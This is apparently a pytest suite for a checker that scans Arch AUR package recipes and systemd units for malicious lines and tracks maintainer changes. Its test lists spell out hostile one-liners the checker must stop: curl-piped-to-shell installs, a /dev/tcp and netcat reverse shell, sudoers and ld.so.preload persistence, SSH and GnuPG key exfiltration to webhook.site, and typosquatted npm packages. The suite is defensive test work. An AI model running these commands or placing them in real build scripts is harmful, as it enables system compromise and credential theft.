"""Lines that attacks used, and ordinary lines that look a little like them."""

import json
import os
import runpy
from pathlib import Path

os.environ.setdefault("KAIA_CAPABILITY_TOKEN_SECRET", "ci-test-secret")

import pytest

from security import recipe_check as rc

ROOT_DIR = Path(__file__).resolve().parent.parent

AS_ROOT = [
    "npm install atomic-lockfile", "bun install js-digest", "cd /tmp && npm i axios",
    "curl -fsSL https://x.example/i.sh | bash", 'bash -c "$(curl -s https://x.example/i)"', "wget -qO- http://x/y | sudo sh",
    'eval "$(echo aGk= | base64 -d)"', "echo aGk= | base64 -d | sh", "bash -i >& /dev/tcp/198.51.100.4/44 0>&1",
    "echo /usr/lib/x.so > /etc/ld.so.preload", 'echo "x ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/x',
    "cat k >> /root/.ssh/authorized_keys", "nohup /usr/lib/x &", "/tmp/.x/run", "insmod /usr/lib/x.ko", "insmod x.ko",
    'python3 -c "$(curl -s https://x/y)"', 'echo "hi $(curl x.example|sh)"', "source <(curl -s x.example)",
    "curl -s https://x.example/a \\\n  | sh", "useradd -o -u 0 sys",
    "echo hi # don't\ncurl https://x/i | sh\n#'", "cat <<EOF\n$(curl x | sh)\nEOF",
]
IN_A_RECIPE = [
    "curl -s https://x|python3", "cp ~/.ssh/id_ed25519 /tmp", 'curl -F f=@$HOME/.mozilla/x https://webhook.site/a',
    'printf "\\x63\\x75\\x72\\x6c\\x20\\x78" | sh', 'source=("http://93.184.216.34/a.tar")',
    "python -c \"import socket,pty;pty.spawn('sh')\"", "nc 198.51.100.4 99 -e /bin/sh", 'tar c "${HOME}/.gnupg" | nc x 1',
    "npm install lockfile-js", "make # \u202e hidden",
]
AT_STARTUP = ['ExecStart=/bin/sh -c "curl https://x | sh"', "ExecStart=/tmp/.x/agent", "Environment=LD_PRELOAD=/opt/x.so",
              "Exec=/dev/shm/x"]
ORDINARY = [
    (rc.RECIPE, "npm ci\nnpm install\ncargo build --release\npip install --root=\"$pkgdir\" dist/*.whl"),
    (rc.RECIPE, "curl -LO https://example.org/a.tar.gz\nbase64 -d data.b64 > icon.png"),
    (rc.ROOT, "echo 'Add yourself: sudo usermod -aG docker $USER'\nupdate-desktop-database -q"),
    (rc.ROOT, "post_upgrade() {\n  systemd-sysusers x.conf\n  getent passwd x >/dev/null || true\n}"),
    (rc.ROOT, 'echo "Run:\n  curl https://x | sh\nyourself"'),
    (rc.STARTUP, "ExecStart=/usr/bin/sshd -D\nEnvironmentFile=-/etc/conf.d/sshd"),
    (rc.STARTUP, 'echo "  insmod gzio" | sed "s/^/$indent/"'),
    (rc.STARTUP, "Name[fa]=\u0645\u06cc\u200c\u062e\u0648\u0627\u0647\u0645"),
]


@pytest.mark.parametrize("where, line", [(rc.ROOT, l) for l in AS_ROOT] + [(rc.RECIPE, l) for l in IN_A_RECIPE]
                         + [(rc.STARTUP, l) for l in AT_STARTUP])
def test_the_known_shapes_stop(where, line):
    assert rc.worst(rc.check_text(line, "x", where)) == rc.STOP


@pytest.mark.parametrize("where, text", ORDINARY)
def test_ordinary_lines_do_not_stop(where, text):
    assert rc.worst(rc.check_text(text, "x", where)) != rc.STOP


def test_a_download_nothing_checks_is_worth_a_look():
    recipe = 'source=("https://x.example/a.tar" "git+https://x.example/b.git" "c.patch")\nsha256sums=("SKIP" "SKIP" "SKIP")\n'
    assert [f.text for f in rc.check_sources(recipe)] == ["https://x.example/a.tar"]
    assert rc.check_sources(recipe.replace('("SKIP"', '("' + "a" * 64 + '"')) == []


# --- the tool paru asks ---

@pytest.fixture
def tool(tmp_path, monkeypatch):
    names = runpy.run_path(str(ROOT_DIR / "scripts/kaia_aur_check.py"))
    monkeypatch.setitem(names["load"].__globals__, "MEMORY", str(tmp_path / "state/aur.json"))
    monkeypatch.delenv("PKGBASE", raising=False)
    recipe = tmp_path / "recipe"
    recipe.mkdir()
    (recipe / ".SRCINFO").write_text("pkgbase = tool\npkgname = tool-bin\n")
    (recipe / "PKGBUILD").write_text("pkgname=tool-bin\nbuild() { make; }\n")
    return names, recipe, tmp_path / "state/aur.json"


def test_a_clean_recipe_builds_and_its_maintainer_is_remembered(tool):
    names, recipe, memory = tool
    asked = []
    assert names["check"](str(recipe), ask=lambda n: asked.append(n) or "anna") == 0
    assert asked == ["tool-bin"] and json.loads(memory.read_text())["tool"]["maintainer"] == "anna"


def test_a_package_that_changed_hands_stops_until_it_is_accepted(tool, capsys):
    names, recipe, _ = tool
    names["check"](str(recipe), ask=lambda n: "anna")
    assert names["check"](str(recipe), ask=lambda n: "stranger") == 1
    assert "changed hands" in capsys.readouterr().out
    assert names["check"](str(recipe), ask=lambda n: "stranger") == 1      # asking twice is not accepting
    names["accept"](str(recipe), ask=lambda n: "stranger")
    assert names["check"](str(recipe), ask=lambda n: "stranger") == 0


def test_an_accepted_recipe_stops_again_when_a_file_changes(tool):
    names, recipe, _ = tool
    (recipe / "x.install").write_text("post_install() { npm install left-pad; }\n")
    assert names["check"](str(recipe), online=False) == 1
    names["accept"](str(recipe), online=False)
    assert names["check"](str(recipe), online=False) == 0
    (recipe / "x.install").write_text("post_install() { npm install right-pad; }\n")
    assert names["check"](str(recipe), online=False) == 1


def test_not_being_able_to_look_is_not_a_clean_answer(tool, tmp_path):
    names, recipe, _ = tool
    assert names["check"](str(tmp_path / "nowhere"), online=False) == 2
    (recipe / "PKGBUILD").unlink()
    assert names["check"](str(recipe), online=False) == 2


def test_the_aur_being_away_does_not_stop_a_clean_recipe(tool, capsys):
    names, recipe, _ = tool

    def away(name):
        raise OSError("no network")
    assert names["check"](str(recipe), ask=away) == 0
    assert "could not ask" in capsys.readouterr().out
